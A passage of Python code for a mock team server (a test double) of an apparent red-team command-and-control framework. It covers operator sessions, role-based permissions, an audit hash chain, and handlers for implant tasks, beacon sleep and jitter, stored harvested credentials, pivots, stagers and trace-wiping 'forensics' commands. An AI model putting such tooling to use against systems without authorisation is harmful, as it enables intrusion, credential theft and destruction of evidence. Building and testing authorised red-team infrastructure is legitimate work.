        if creds is not None:
            self._creds_result(snapshot, task_id, creds)
        # A stage of a multi-stage task hands its output to the next stage.
        self._advance_chain(task_id, raw)

    # -- operators -------------------------------------------------------
    def _operator_loop(
        self,
        stream: netio.Stream,
        result: handshake.HandshakeResult,
        addr: str,
        inbox: Optional["queue.Queue[Dict[str, Any]]"] = None,
    ) -> None:
        sess = result.session
        if inbox is None:
            # A caller that did not subscribe the peer first (the tests that
            # drive the loop directly) still gets a working subscription.
            inbox = queue.Queue(maxsize=512)
            with self._lock:
                self.subscribers.append((result.peer_id, inbox))
                self.op_sessions[result.peer_id] = {
                    "name": result.peer_id,
                    "role": self.roles.get(result.peer_id, "operator"),
                    "peer": addr,
                    "transport": "tcp/operator",
                    "since": _now(),
                    "focus": "",
                    "focus_at": "",
                    "last_seen": time.time(),
                }
            self.emit("operator.connected", result.peer_id)

        # Both the event pusher and the request handler write to this
        # connection, so they must share one gate: see netio.SendGate.
        gate = netio.SendGate(sess, stream)

        def writer() -> None:
            while not self._stop.is_set():
                try:
                    ev = inbox.get(timeout=0.2)
                except queue.Empty:
                    continue
                try:
                    gate.send(wire.MsgType.OP_EVENT, ev)
                except (OSError, netio.StreamError, session.SessionError):
                    return

        wt = threading.Thread(target=writer, daemon=True)
        wt.start()
        try:
            while not self._stop.is_set():
                raw = stream.recv_frame()
                msg_type, req = sess.decrypt_message(raw)
                if msg_type == wire.MsgType.PADDING:
                    # Padding frames carry random bytes and are ignored.
                    continue
                if msg_type != wire.MsgType.OP_REQUEST:
                    break
                with self._lock:
                    # NB: `session` is the module; do not shadow it here.
                    presence = self.op_sessions.get(result.peer_id)
                    if presence is not None:
                        presence["last_seen"] = time.time()
                resp = self.dispatch(req, operator=result.peer_id, peer=addr)
                gate.send(wire.MsgType.OP_RESPONSE, resp)
        except (netio.StreamError, session.SessionError, OSError, ValueError):
            pass
        finally:
            with self._lock:
                self.subscribers = [(n, q) for (n, q) in self.subscribers if q is not inbox]
                self.op_sessions.pop(result.peer_id, None)
            stream.close()

    # Mirrors server/internal/rbac/resources.go: minimum role per command.
    ROLE_RANK = {"viewer": 1, "operator": 2, "admin": 3}
    REQUIREMENTS = {
        "ping": "viewer",
        "whoami": "viewer",
        "server.stats": "viewer",
        "audit.tail": "viewer",
        # The verification of the ledger walks the whole trail, so it is
        # the work of an operator.
        "audit.verify": "operator",
        "operators.list": "viewer",
        "agents.list": "viewer",
        "agents.info": "viewer",
        "task.get": "viewer",
        "task.list": "viewer",
        "chat.history": "viewer",
        # Who is in the channel is presence, like the operator list.
        "chat.operators": "viewer",
        "schedule.list": "viewer",
        "task.submit": "operator",
        "task.cancel": "operator",
        "task.retry": "operator",
        "events.list": "viewer",
        "engagement.wipe": "admin",
        "sessions.list": "viewer",
        "task.bulk": "operator",
        "task.chain": "operator",
        "alerts.list": "viewer",
        "agents.kill": "operator",
        "agents.exit": "operator",
        "agents.sleep": "operator",
        "agents.policy": "operator",
        "agents.tag": "operator",
        "chat.send": "operator",
        "schedule.add": "operator",
        "task.claim": "operator",
        "task.release": "operator",
        # Handing a task to a colleague orders human work as well.
        "task.assign": "operator",
        "operators.focus": "operator",
        # The workflow layer: writing and running a workflow is operator
        # work, watching one is harmless.
        "workflow.list": "viewer",
        "workflow.status": "viewer",
        "workflow.add": "operator",
        "workflow.remove": "operator",
        "workflow.run": "operator",
        # The quiet window is an admin decision; reading the queue is
        # harmless; the priority of a task is the operator's call.
        "server.quiet": "admin",
        # The credentials of the server itself.
        "keys.rotate": "admin",
        "tokens.rotate": "admin",
        "tokens.list": "viewer",
        "server.queue": "viewer",
        # A hold is a hand on one queue, a freeze is the lock of the whole
        # engagement; reading either is harmless, comparing two hosts is a
        # reading twice.
        "queue.hold": "operator",
        "queue.release": "operator",
        "queue.holds": "viewer",
        "engagement.freeze": "admin",
        "engagement.state": "viewer",
        "fleet.compare": "viewer",
        "task.priority": "operator",
        "schedule.remove": "admin",
        "events.test": "admin",
        # The server-side file store: reading it is harmless, filling it
        # and pushing its contents to a host is an operator action.
        "artifact.list": "viewer",
        "artifact.get": "viewer",
        "artifact.put": "operator",
        "artifact.remove": "operator",
        "artifact.push": "operator",
        # A panic ends the engagement on the target side.
        "agents.panic": "admin",
        # The zero-footprint wipe: reading the surface of a host is a
        # viewer's work, removing the traces is an operator's, and the
        # end of the implant belongs to the person who owns the
        # engagement.
        "forensics.survey": "viewer",
        "forensics.report": "viewer",
        "forensics.verify": "viewer",
        "forensics.timeline": "viewer",
        "forensics.wipe": "operator",
        "forensics.self": "admin",
        "forensics.decommission": "admin",
        "forensics.deadman": "admin",
        # The hunt: the catalogue of the indicators is a read, and the
        # sweep that sends it to the hosts is the work of the hunt.
        "hunt.list": "viewer",
        "hunt.add": "operator",
        "hunt.remove": "operator",
        "hunt.sweep": "operator",
        # The health of the fleet is a read of the inventory.
        "health.fleet": "viewer",
        # The evidence files: reading a case is harmless, writing into
        # one is the work of the engagement.
        "case.list": "viewer",
        "case.get": "viewer",
        "case.create": "operator",
        "case.add": "operator",
        "case.close": "operator",
        # The two-person rule: reading the queue is harmless, asking for
        # an operation and deciding it are the work of the team.
        "approval.list": "viewer",
        "approval.get": "viewer",
        "approval.request": "operator",
        "approval.approve": "operator",
        "approval.deny": "operator",
        # The tripwires: reading the ledger is harmless, planting and
        # looking at the files on the hosts is the work of the team.
        "canary.list": "viewer",
        "canary.get": "viewer",
        "canary.plant": "operator",
        "canary.check": "operator",
        "canary.remove": "operator",
        # The file of a host is a read of everything the server knows.
        "dossier.get": "viewer",
        "dossier.list": "viewer",
        # The baseline: reading it is harmless; the changes are the
        # work of the team.
        "baseline.add": "operator",
        "baseline.list": "viewer",
        "baseline.remove": "operator",
        "baseline.check": "operator",
        # The notes of the team: reading them is a read, writing them
        # is the work of the operator.
        "note.add": "operator",
        "note.list": "viewer",
        "note.remove": "operator",
        "note.show": "viewer",
        # The wires to the outside world: writing one down, taking one
        # away and ringing one are the work of the operator; reading
        # the ledger is a read.
        "hook.add": "operator",
        "hook.list": "viewer",
        "hook.remove": "operator",
        "hook.test": "operator",
        # The wall of the techniques and the digging box are reads.
        "attack.coverage": "viewer",
        "search.query": "viewer",
        # The rhythm and the reuse are reads; the silences are
        # promises, and a promise is written by the operator.
        "rhythm.get": "viewer",
        "rhythm.fleet": "viewer",
        "dwell.fleet": "viewer",
        "dwell.host": "viewer",
        "dwell.coverage": "viewer",
        "creds.reuse": "viewer",
        "creds.path": "viewer",
        "exposure.paths": "viewer",
        "silence.add": "operator",
        "onboard.add": "operator",
        "onboard.list": "viewer",
        "onboard.remove": "operator",
        "onboard.run": "operator",
        "pivot.map": "viewer",
        "artifact.verify": "viewer",
        "task.ledger-dig": "viewer",
        "pivot.extend": "operator",
        "tag.rule.add": "operator",
        "tag.rule.list": "viewer",
        "tag.rule.remove": "operator",
        "silence.list": "viewer",
        "silence.remove": "operator",
        # The second factor: reading who has one is a read; making one
        # and taking it away is the work of an admin.
        "operator.otp.status": "viewer",
        "operator.otp.rotate": "operator",
        "operator.otp.remove": "operator",
        # The route of an agent: reading it is harmless, changing it
        # changes how the implant reaches the server.
        "transport.get": "viewer",
        "transport.list": "viewer",
        "transport.set": "operator",
        "pivot.list": "viewer",
        "pivot.open": "operator",
        "pivot.close": "operator",
        "pivot.claim": "viewer",
        "pivot.release": "operator",
        "vpn.status": "viewer",
        "vpn.peers": "viewer",
        "vpn.allocate": "operator",
        "vpn.routes": "viewer",
        "vpn.route": "operator",
        "vpn.ping": "operator",
        "armory.list": "viewer",
        "armory.search": "viewer",
        "armory.needs": "viewer",
        "armory.versions": "viewer",
        "armory.resolve": "viewer",
        "armory.install": "operator",
        "armory.import": "operator",
        "armory.run": "operator",
        "armory.remove": "admin",
        "alias.list": "viewer",
        "alias.run": "operator",
        # The namespace is shared: the team writes the aliases everybody
        # uses, and the trail says who wrote what.
        "alias.add": "operator",
        "alias.remove": "operator",
        "team.sync": "viewer",
        # The handover document only reads the engagement.
        "team.handover": "viewer",
        "stager.generate": "admin",
    }

    def _claim_state(self, task: Dict[str, Any]) -> Dict[str, Any]:
        """The state of the claim of a task.

        The claim lives as long as the operator that holds it keeps its
        presence: a console that died releases the task.
        """
        holder = str(task.get("claimed_by", "") or "")
        if not holder:
            return {}
        now = time.time()
        with self._lock:
            live = self.op_sessions.get(holder)
        alive = live is not None and (now - live.get("last_seen", now)) < CLAIM_LEASE
        claimed_at = float(task.get("claimed_at", now) or now)
        return {
            "claimed_age": int(max(0.0, now - claimed_at)),
            "claim_state": "live" if alive else "expired",
            "claim_expires_at": int(claimed_at + CLAIM_LEASE),
        }

    def min_role(self, cmd: str) -> str:
        return self.REQUIREMENTS.get(cmd, "admin")

    def allowed(self, role: str, cmd: str) -> bool:
        return self.ROLE_RANK.get(role, 0) >= self.ROLE_RANK.get(self.min_role(cmd), 99)

    def _due_schedules(self) -> None:
        """Fire recurring tasks; the mock uses the same rules as the hub."""
        now = time.time()
        fired = []
        with self._lock:
            for sc in self.schedules.values():
                if sc["next_run"] > now:
                    continue
                sc["next_run"] = now + sc["every"]
                sc["runs"] += 1
                fired.append(dict(sc))
        for sc in fired:
            with self._lock:
                agent = self.agents.get(sc["agent_id"])
                if agent is None:
                    continue
                # A burned agent takes no new work, and an agent that
                # advertised its capabilities is never asked for a kind it
                # cannot run: the same rule the Go server applies.
                if agent.get("panicked"):
                    continue
                caps = list(agent.get("caps") or [])
                if caps and sc["kind"] not in caps:
                    continue
                task = {
                    "id": new_id("t"),
                    "agent_id": sc["agent_id"],
                    "kind": sc["kind"],
                    "args": sc["args"],
                    "state": "queued",
                    "code": 0,
                    "out": b"",
                    "err": "",
                    "created": _now(),
                }
                self.tasks[task["id"]] = task
                sc["last_task"] = task["id"]
            self.emit("schedule.fired", sc["agent_id"], task_id=task["id"],
                      data={"schedule_id": sc["id"], "kind": sc["kind"]})

    def dispatch(self, req: Dict[str, Any], operator: str = "mock", peer: str = "") -> Dict[str, Any]:
        """Handle one RPC and record it in the in-memory audit trail."""
        started = time.monotonic()
        resp = self._handle(req, operator)
        entry = {
            "at": _now(),
            "operator": operator,
            "peer": peer,
            "transport": "tcp/operator",
            "cmd": str(req.get("cmd", "")),
            "ok": bool(resp.get("ok")),
            "err": str(resp.get("err", "")),
            "agent_id": str((req.get("args") or {}).get("id", "")),
            "task_id": str((req.get("args") or {}).get("task_id", "")
                           or (resp.get("data") or {}).get("task_id", "")),
            "detail": " ".join(f"{k}={v}" for k, v in sorted((req.get("args") or {}).items())),
            "ms": int((time.monotonic() - started) * 1000),
        }
        with self._lock:
            # The ledger of the operator is a chain of hashes: a line
            # that was edited after the fact breaks the chain.
            entry["hash"] = _audit_chain_hash(self._audit_head(), entry)
            self._audit_head_value = entry["hash"]
            self.audit_entries.append(entry)
            if len(self.audit_entries) > 2000:
                del self.audit_entries[:1000]
                # The chain starts again where the trail starts: the
                # oldest entries are gone, so the first entry of the
                # trail follows the empty head.
                _rechain_audit(self.audit_entries)
        return resp

    def _audit_head(self) -> str:
        """The hash of the last entry of the ledger."""
        return self._audit_head_value

    def _handle(self, req: Dict[str, Any], operator: str = "mock") -> Dict[str, Any]:
        rid = req.get("rid", 0)
        cmd = str(req.get("cmd", ""))
        args = req.get("args") or {}
        resp: Dict[str, Any] = {"rid": rid, "ok": False, "data": {}}

        def ok(data: Dict[str, Any]) -> Dict[str, Any]:
            resp["ok"] = True
            resp["data"] = data
            return resp

        def fail(msg: str) -> Dict[str, Any]:
            resp["err"] = msg
            return resp

        role = self.roles.get(operator, "operator")
        scopes = self.token_scopes.get(operator, [])
        # The scopes narrow the role; they never widen it.  The wildcard
        # means "no narrowing", so the role alone decides.
        if scopes and cmd not in scopes and "*" not in scopes:
            return fail(
                f"permission denied: {cmd!r} is not in your scopes (role {role})"
            )
        if not self.allowed(role, cmd):
            return fail(
                f"permission denied: {cmd!r} requires role {self.min_role(cmd)} (you are {role})"
            )
        # A frozen engagement refuses every hand that would change it: the
        # readings and the lock itself are the two exceptions, and the
        # refusal is counted so the state reading can say how loud the
        # team was while it was held.
        frozen = self.frozen
        if frozen is not None and cmd != "engagement.freeze" \
                and self.min_role(cmd) != "viewer":
            self.freeze_refused += 1
            self.freeze_last = cmd
            until = "until it is lifted by hand"
            if frozen.get("until"):
                until = "until " + _stamp(frozen["until"])
            return fail(
                f"the engagement is frozen by {frozen.get('by', '?')} since "
                f"{_stamp(frozen.get('since', _now()))}, {until}: {cmd!r} is refused"
            )
        self.token_last_used[operator] = time.time()

        if cmd == "ping":
            return ok({"pong": _now()})

        if cmd == "keys.rotate":
            target = str(args.get("target", "agent") or "agent").strip()
            if target not in ("agent", "agent_psk", "psk"):
                return fail(
                    f"keys.rotate: unknown target {target!r} "
                    "(want agent, or use tokens.rotate for an operator)"
                )
            try:
                fresh = self.rotate_agent_psk(
                    str(args.get("psk", "") or "") or None
                )
            except ValueError as exc:
                return fail(f"keys.rotate: {exc}")
            self.emit("keys.rotated", operator,
                      data={"target": "agent", "overlap": int(self.key_overlap)})
            return ok({
                "target": "agent",
                # The new key is a text: the operator copies it into the
                # configuration of the beacons.
                "psk": fresh,
                "overlap": int(self.key_overlap),
                "note": "the previous key still works for the overlap; "
                        "give the new key to the beacons",
            })

        if cmd == "tokens.rotate":
            name = str(args.get("operator", "") or args.get("name", "") or "").strip()
            if not name:
                return fail("tokens.rotate: an operator is required")
            # The role is only changed when the caller says so.
            role = str(args.get("role", "") or self.roles.get(name, "operator"))
            if role not in self.ROLE_RANK:
                return fail(f"tokens.rotate: unknown role {role!r}")
            scopes = args.get("scopes") or []
            if isinstance(scopes, str):
                scopes = [s.strip() for s in scopes.split(",") if s.strip()]
            scopes = sorted({str(s) for s in scopes})
            for scope in scopes:
                if scope != "*" and scope not in self.REQUIREMENTS:
                    return fail(f"tokens.rotate: unknown command {scope!r} in the scopes")
            expires = float(args.get("expires_at", 0) or 0)
            token = str(args.get("token", "") or "")
            if token and len(token) < 16:
                return fail("tokens.rotate: the token must be at least 16 characters")
            fresh = self.rotate_token(name, role, scopes, expires, token or None)
            self.emit("token.rotated", operator,
                      data={"target": name, "role": role})
            return ok({
                "operator": name,
                "role": role,
                "scopes": scopes,
                "expires": int(expires),
                "token": fresh,
                "overlap": int(self.key_overlap),
                "note": "the previous token still works for the overlap",
            })

        if cmd == "tokens.list":
            rows = self.token_state()
            return ok({"tokens": rows, "count": len(rows)})

        if cmd == "whoami":
            scopes = self.token_scopes.get(operator, [])
            caps = sorted(c for c in self.REQUIREMENTS if self.allowed(role, c))
            if scopes:
                caps = sorted(c for c in caps if c in scopes or "*" in scopes)
            return ok(
                {
                    "name": operator,
                    "role": role,
                    "scopes": list(scopes),
                    "peer": "127.0.0.1:0",
                    "transport": "tcp/operator",
                    "since": _now(),
                    "focus": (self.op_sessions.get(operator) or {}).get("focus", ""),
                    "capabilities": caps,
                }
            )

        if cmd == "chat.send":
            text = str(args.get("text", "")).strip()
            if not text:
                return fail("chat.send needs non-empty text")
            to = str(args.get("to", "") or "").strip()
            with self._lock:
                if to and to not in self.op_sessions:
                    return fail(f"chat.send: {to!r} is not a connected operator")
                message = {"from": operator, "role": role, "text": text[:2000], "at": _now()}
                if to:
                    message["to"] = to
                mentions = _parse_mentions(text)
                if mentions:
                    message["mentions"] = mentions
                self.chat.append(message)
                del self.chat[:-200]
            self.emit("chat", data=dict(message), to=to, sender=operator)
            out = {"at": message["at"], "from": operator}
            if to:
                out["to"] = to
            return ok(out)

        if cmd == "chat.history":
            limit = int(args.get("limit", 50) or 50)
            with self._lock:
                return ok({"messages": [dict(m) for m in self.chat[-limit:]]})

        if cmd == "chat.operators":
            # Who is in the channel: the consoles, what they are working
            # on and how long they have been quiet.
            now = time.time()
            rows = []
            with self._lock:
                for name, live in sorted(self.op_sessions.items()):
                    idle = int(max(0.0, now - live.get("last_seen", now)))
                    rows.append({
                        "name": name,
                        "role": live.get("role", ""),
                        "focus": live.get("focus", ""),
                        "focus_at": live.get("focus_at", ""),
                        "idle_sec": idle,
                        "silent": idle >= PRESENCE_TTL,
                        "stale": idle >= CLAIM_LEASE,
                        "since": live.get("since", ""),
                        "transport": live.get("transport", ""),
                        "expires_at": int(now - idle + PRESENCE_TTL),
                    })
            return ok({"operators": rows, "count": len(rows)})

        if cmd == "schedule.add":
            agent_id = str(args.get("id", ""))
            kind = str(args.get("kind", ""))
            every = int(args.get("every", 0) or 0)
            guard = self._forensic_guard(role, kind)
            if guard:
                return fail(f"schedule.add: {guard}")
            with self._lock:
                if agent_id not in self.agents:
                    return fail(f"schedule.add: unknown agent {agent_id!r}")
                if every < 5 or every > 86400:
                    return fail("schedule.add: interval out of range")
                schedule = {
                    "id": new_id("s"),
                    "agent_id": agent_id,
                    "kind": kind,
                    "args": args.get("args") or {},
                    "every": every,
                    "enabled": True,
                    "runs": 0,
                    "next_run": time.time() + every,
                    "created": _now(),
                    "last_task": "",
                    "by": operator,
                }
                self.schedules[schedule["id"]] = schedule
            self.emit("schedule.created", agent_id, data={"schedule_id": schedule["id"]})
            return ok(
                {
                    "schedule_id": schedule["id"],
                    "agent_id": agent_id,
                    "kind": kind,
                    "every": every,
                    "next_run": int(schedule["next_run"]),
                }
            )

        if cmd == "schedule.list":
            with self._lock:
                items = [dict(sc) for sc in self.schedules.values()]
            return ok({"schedules": items})

        if cmd == "schedule.remove":
            schedule_id = str(args.get("schedule_id", ""))
            with self._lock:
                if schedule_id not in self.schedules:
                    return fail(f"schedule.remove: unknown schedule {schedule_id!r}")
                del self.schedules[schedule_id]
            self.emit("schedule.removed", data={"schedule_id": schedule_id})
            return ok({"schedule_id": schedule_id, "removed": True})

        if cmd == "server.stats":
            with self._lock:
                return ok(
                    {
                        "agents_total": len(self.agents),
                        "agents_online": sum(
                            1 for a in self.agents.values() if a["state"] == "online"
                        ),
                        "tasks_total": len(self.tasks),
                        "tasks_pending": sum(
                            1 for t in self.tasks.values() if t["state"] in ("queued", "delivered")
                        ),
                        "operators": len(self.subscribers),
                        "schedules": len(self.schedules),
                        "protocol": "umbra/v1",
                        "note": "mock server (test double)",
                    }
                )

        if cmd == "operators.list":
            with self._lock:
                backlog: Dict[str, int] = {}
                for name, q in self.subscribers:
                    backlog[name] = backlog.get(name, 0) + q.qsize()
                now = time.time()
                ops = []
                for i, (name, live) in enumerate(sorted(self.op_sessions.items())):
                    idle = int(max(0.0, now - live.get("last_seen", now)))
                    ops.append(
                        {
                            "id": i + 1,
                            "name": name,
                            "role": live.get("role", ""),
                            # The scopes of the token, when it has any.
                            "scopes": list(self.token_scopes.get(name, [])),
                            "peer": live.get("peer", ""),
                            "transport": live.get("transport", ""),
                            "since": live.get("since", ""),
                            "backlog": backlog.get(name, 0),
                            "focus": live.get("focus", ""),
                            "focus_at": live.get("focus_at", ""),
                            "idle_sec": idle,
                            # The presence expires: a console that stopped
                            # talking is silent, and after the lease it is
                            # stale and holds no claim any more.
                            "silent": idle >= PRESENCE_TTL,
                            "stale": idle >= CLAIM_LEASE,
                            "expires_at": int(now - idle + PRESENCE_TTL),
                        }
                    )
            return ok({"operators": ops, "count": len(ops)})

        if cmd == "agents.list":
            with self._lock:
                rows = [dict(a) for a in self.agents.values()
                        if _agent_matches(a, args)]
            return ok({"agents": rows, "count": len(rows)})

        if cmd in ("creds.list", "creds.search", "creds.export"):
            agent = str(args.get("agent", "") or "")
            kind = str(args.get("kind", "") or "")
            query = str(args.get("query", "") or "")
            if cmd == "creds.search" and not query.strip():
                return fail("creds.search needs a query")
            needle = query.strip().lower()
            with self._lock:
                rows = []
                for record in self.credentials:
                    if agent and record["agent_id"] != agent:
                        continue
                    if kind and record["kind"] != kind:
                        continue
                    if needle:
                        hay = " ".join([
                            record["account"], record["target"], record["source"],
                            record["kind"], record["note"], record["agent_id"],
                        ]).lower()
                        if needle not in hay:
                            continue
                    row = dict(record)
                    if cmd != "creds.export":
                        row["secret"] = ""
                    rows.append(row)
            return ok({"credentials": rows, "count": len(rows),
                       "encrypted": True})

        if cmd == "agents.tag":
            tags = _string_list(args.get("tags") or args.get("tag"))
            if not tags:
                return fail("agents.tag needs at least one tag")
            mode = str(args.get("mode", "add") or "add")
            if mode not in ("add", "remove", "set"):
                return fail("agents.tag: mode must be add, remove or set")
            if not _has_targets(args):
                return fail("agents.tag: no targets")
            targets = _select_agents(self.agents, args)
            updated = []
            with self._lock:
                for rec in targets:
                    current = [str(t) for t in rec.get("tags", [])]
                    if mode == "set":
                        current = list(tags)
                    elif mode == "remove":
                        current = [t for t in current if t not in tags]
                    else:
                        for tag in tags:
                            if tag not in current:
                                current.append(tag)
                    rec["tags"] = sorted(current)
                    updated.append(rec["id"])
            self.emit("agent.tags", updated[0] if updated else "",
                      data={"tags": tags, "mode": mode})
            return ok({"updated": updated, "tags": tags, "mode": mode})

        if cmd == "agents.policy":
            if "sleep" not in args or "jitter" not in args:
                return fail("agents.policy needs numeric sleep and jitter")
            sleep = int(args.get("sleep"))
            jitter = int(args.get("jitter"))
            obfuscate = args.get("obfuscate")
            if not _has_targets(args):
                return fail("agents.policy: no targets")
            targets = _select_agents(self.agents, args)
            updated = []
            with self._lock:
                for rec in targets:
                    rec["sleep"] = sleep
                    rec["jitter"] = jitter
                    if isinstance(obfuscate, bool):
                        rec["obfuscate"] = obfuscate
                    updated.append(rec["id"])
            for agent_id in updated:
                self.emit("agent.policy", agent_id,
                          data={"sleep": sleep, "jitter": jitter})
            out = {"updated": updated, "sleep": sleep, "jitter": jitter}
            if isinstance(obfuscate, bool):
                out["obfuscate"] = obfuscate
            return ok(out)

        if cmd == "agents.info":
            with self._lock:
                rec = self.agents.get(str(args.get("id", "")))
                if rec is None:
                    return fail("unknown agent")
                data = dict(rec)
                data["tasks"] = [dict(t) for t in self.tasks.values() if t["agent_id"] == rec["id"]][-20:]
                return ok(data)

        if cmd == "task.submit":
            agent_id = str(args.get("id", ""))
            kind = str(args.get("kind", ""))
            # The key of the submission: a retried click answers with the
            # task it already made, inside the window of five minutes.
            idem = str(args.get("idem", "") or "").strip()
            if len(idem) > 120:
                return fail("task.submit: the idem key is longer than 120 characters")
            if idem:
                with self._lock:
                    seen = self.idem_keys.get(idem)
                    if seen and _now() - seen[1] <= 300:
                        return ok({"task_id": seen[0], "duplicate": True,
                                   "by": operator, "idem": idem})
                    if seen:
                        self.idem_keys.pop(idem, None)
            if self.quiet:
                return fail("the server is in its quiet window")
            problem = self._refusal(agent_id, kind)
            if problem:
                return fail(problem)
            guard = self._forensic_guard(role, kind)
            if guard:
                return fail(f"task.submit: {guard}")
            try:
                deadline = _parse_deadline(args.get("deadline"))
                not_before = _parse_not_before(args.get("not_before"))
                timeout = _parse_timeout(args.get("timeout"))
            except ValueError as exc:
                return fail("task.submit: %s" % exc)
            if deadline and not_before and not_before >= deadline:
                return fail("task.submit: not_before is at or after the deadline")
            # The ledger: the console that asked, and the shelf that
            # sent it down when there is one.
            source = str(args.get("source", "") or "").strip()[:64]
            task = self._queue_task(agent_id, kind, args.get("args") or {},
                                    deadline=deadline, timeout=timeout,
                                    not_before=not_before,
                                    by=operator, source=source)
            if idem:
                with self._lock:
                    self.idem_keys[idem] = (task["id"], _now())
                    if len(self.idem_keys) > 4096:
                        oldest = min(self.idem_keys,
                                     key=lambda k: self.idem_keys[k][1])
                        self.idem_keys.pop(oldest, None)
            reply = {"task_id": task["id"], "agent_id": agent_id,
                     "state": task["state"], "by": operator,
                     "source": source, "duplicate": False}
            if idem:
                reply["idem"] = idem
            return ok(reply)

        if cmd == "task.get":
            with self._lock:
                task = self.tasks.get(str(args.get("task_id", "")))
                if task is None:
                    return fail("unknown task")
                snapshot = dict(task)
            row = _task_out(snapshot)
            row.update(self._claim_state(snapshot))
            return ok(row)

        if cmd == "task.list":
            agent_id = str(args.get("id", ""))
            kind = str(args.get("kind", "") or "")
            state = str(args.get("state", "") or "")
            assigned = str(args.get("assigned", "") or "")
            limit = int(args.get("limit", 50))
            with self._lock:
                items = [t for t in self.tasks.values()
                         if (not agent_id or t["agent_id"] == agent_id)
                         and (not kind or t["kind"] == kind)
                         and (not state or t["state"] == state)
                         and (not assigned or t.get("assigned_to", "") == assigned)]
            rows = []
            for task in items[-limit:]:
                row = _task_out(task)
                row.update(self._claim_state(task))
                rows.append(row)
            return ok({"tasks": rows, "count": len(rows)})

        if cmd == "task.assign":
            # Handing a task to a colleague: the assignment is not a
            # claim, it says who is expected to work on the task.
            task_id = str(args.get("task_id", ""))
            to = str(args.get("to", "") or "").strip()
            with self._lock:
                task = self.tasks.get(task_id)
                if task is None:
                    return fail("task.assign: no such task")
                if to and to not in self.op_sessions:
                    return fail(f"task.assign: {to!r} is not a connected operator")
                if task.get("state") in ("done", "failed", "cancelled"):
                    return fail(f"task.assign: task {task_id} is already {task['state']}")
                if to:
                    task["assigned_to"] = to
                    task["assigned_at"] = _now()
                else:
                    task.pop("assigned_to", None)
                    task.pop("assigned_at", None)
                snapshot = dict(task)
            # The event is broadcast: the whole team sees who passed what
            # to whom, and the colleague finds it in their inbox.
            self.emit("task.assigned", snapshot["agent_id"], task_id=task_id,
                      data={"assigned_to": to, "assigned_by": operator})
            return ok({"task_id": task_id, "assigned_to": to, "assigned_by": operator})

        if cmd == "task.bulk":
            kind = str(args.get("kind", "") or "")
            if not kind:
                return fail("task.bulk needs a task kind")
            task_args = args.get("args") or {}
            guard = self._forensic_guard(role, kind)
            if guard:
                return fail(f"task.bulk: {guard}")
            if not _has_targets(args):
                return fail("task.bulk: no targets")
            try:
                not_before = _parse_not_before(args.get("not_before"))
            except ValueError as exc:
                return fail("task.bulk: %s" % exc)
            targets = _select_agents(self.agents, args)
            rows = []
            skipped = []
            for rec in targets:
                agent_id = rec["id"]
                # A host that cannot run the kind (or that was burned) is
                # reported instead of being queued a task it will refuse.
                problem = self._refusal(agent_id, kind)
                if problem:
                    skipped.append({"agent_id": agent_id, "err": problem})
                    continue
                task = self._queue_task(agent_id, kind, task_args, not_before=not_before)
                rows.append({"agent_id": agent_id, "task_id": task["id"],
                             "state": "queued"})
            return ok({"tasks": rows, "count": len(rows), "skipped": skipped})

        if cmd == "server.quiet":
            # The maintenance window: the beacons keep checking in and get
            # nothing, and nothing new is queued.
            on = args.get("on")
            if on is None:
                on = True
            self.quiet = bool(on)
            until = int(args.get("until", 0) or 0)
            self.quiet_until = until if self.quiet else 0
            answer: Dict[str, Any] = {"quiet": self.quiet}
            if self.quiet_until:
                answer["until"] = self.quiet_until
            return ok(answer)

        if cmd == "queue.hold":
            # The hand of an operator on one queue: the work of the host
            # keeps queueing up, nothing is delivered until the hold
            # lifts, and a hold may carry its own end.
            agent_id = str(args.get("agent", "") or "").strip()
            if not agent_id:
                return fail("queue.hold needs agent")
            with self._lock:
                if agent_id not in self.agents:
                    return fail(f"queue.hold: there is no agent called {agent_id!r}")
                seconds = int(args.get("seconds", 0) or 0)
                if seconds < 0:
                    return fail("queue.hold: seconds cannot be negative")
                if 0 < seconds < 5:
                    return fail("queue.hold: a hold lasts at least five seconds, or zero for ever")
                if seconds > 604800:
                    return fail("queue.hold: a hold lasts at most a week")
                hold = {
                    "agent": agent_id,
                    "by": operator,
                    "reason": str(args.get("reason", "") or "").strip(),
                    "since": _now(),
                    "until": (_now() + seconds) if seconds else 0,
                }
                self.holds[agent_id] = hold
                queued = sum(1 for t in self.tasks.values()
                             if t["agent_id"] == agent_id and t["state"] == "queued")
                data = dict(hold, queued=queued)
            self.emit("queue.held", agent_id, data=dict(data))
            return ok(data)

        if cmd == "queue.release":
            agent_id = str(args.get("agent", "") or "").strip()
            if not agent_id:
                return fail("queue.release needs agent")
            with self._lock:
                hold = self.holds.pop(agent_id, None)
                if hold is None:
                    return fail(f"queue.release: the queue of {agent_id!r} was not held")
                queued = sum(1 for t in self.tasks.values()
                             if t["agent_id"] == agent_id and t["state"] == "queued")
                held_sec = _now() - int(hold["since"])
                data = {"agent": agent_id, "released": True,
                        "held_by": hold["by"], "held_sec": held_sec,
                        "queued": queued}
            self.emit("queue.released", agent_id,
                      data={"by": operator, "held_by": hold["by"],
                            "held_sec": held_sec})
            return ok(data)

        if cmd == "queue.holds":
            with self._lock:
                holds = [dict(h) for h in self.holds.values()]
                queued = {}
                for t in self.tasks.values():
                    if t["state"] == "queued":
                        queued[t["agent_id"]] = queued.get(t["agent_id"], 0) + 1
            rows = []
            now = _now()
            for hold in holds:
                row = dict(hold)
                row["held_sec"] = int(now - int(hold["since"]))
                row["queued"] = int(queued.get(hold["agent"], 0))
                row["indefinite"] = not hold.get("until")
                if hold.get("until"):
                    row["left_sec"] = int(hold["until"] - now)
                rows.append(row)
            rows.sort(key=lambda r: r["since"])
            return ok({"holds": rows, "count": len(rows)})

        if cmd == "engagement.freeze":
            on = args.get("on", True)
            if isinstance(on, str):
                on = on.strip().lower() in ("1", "true", "on", "yes")
            if not on:
                with self._lock:
                    moment = self.frozen
                    if moment is None:
                        return ok({"frozen": False, "was": False})
                    self.frozen = None
                    self.freeze_thawed_by = operator
                    held_sec = _now() - int(moment["since"])
                self.emit("engagement.thawed",
                          data={"by": operator, "held_by": moment["by"],
                                "held_sec": held_sec, "expired": False})
                return ok({"frozen": False, "was": True,
                           "held_by": moment["by"], "held_sec": held_sec})
            seconds = int(args.get("seconds", 0) or 0)
            if seconds < 0:
                return fail("engagement.freeze: seconds cannot be negative")
            if 0 < seconds < 30:
                return fail("engagement.freeze: a freeze lasts at least thirty seconds, or zero for ever")
            if seconds > 86400:
                return fail("engagement.freeze: a freeze lasts at most a day")
            moment = {"by": operator,
                      "note": str(args.get("note", "") or "").strip(),
                      "since": _now(),
                      "until": (_now() + seconds) if seconds else 0}
            with self._lock:
                self.frozen = moment
                self.freeze_refused = 0
                self.freeze_last = ""
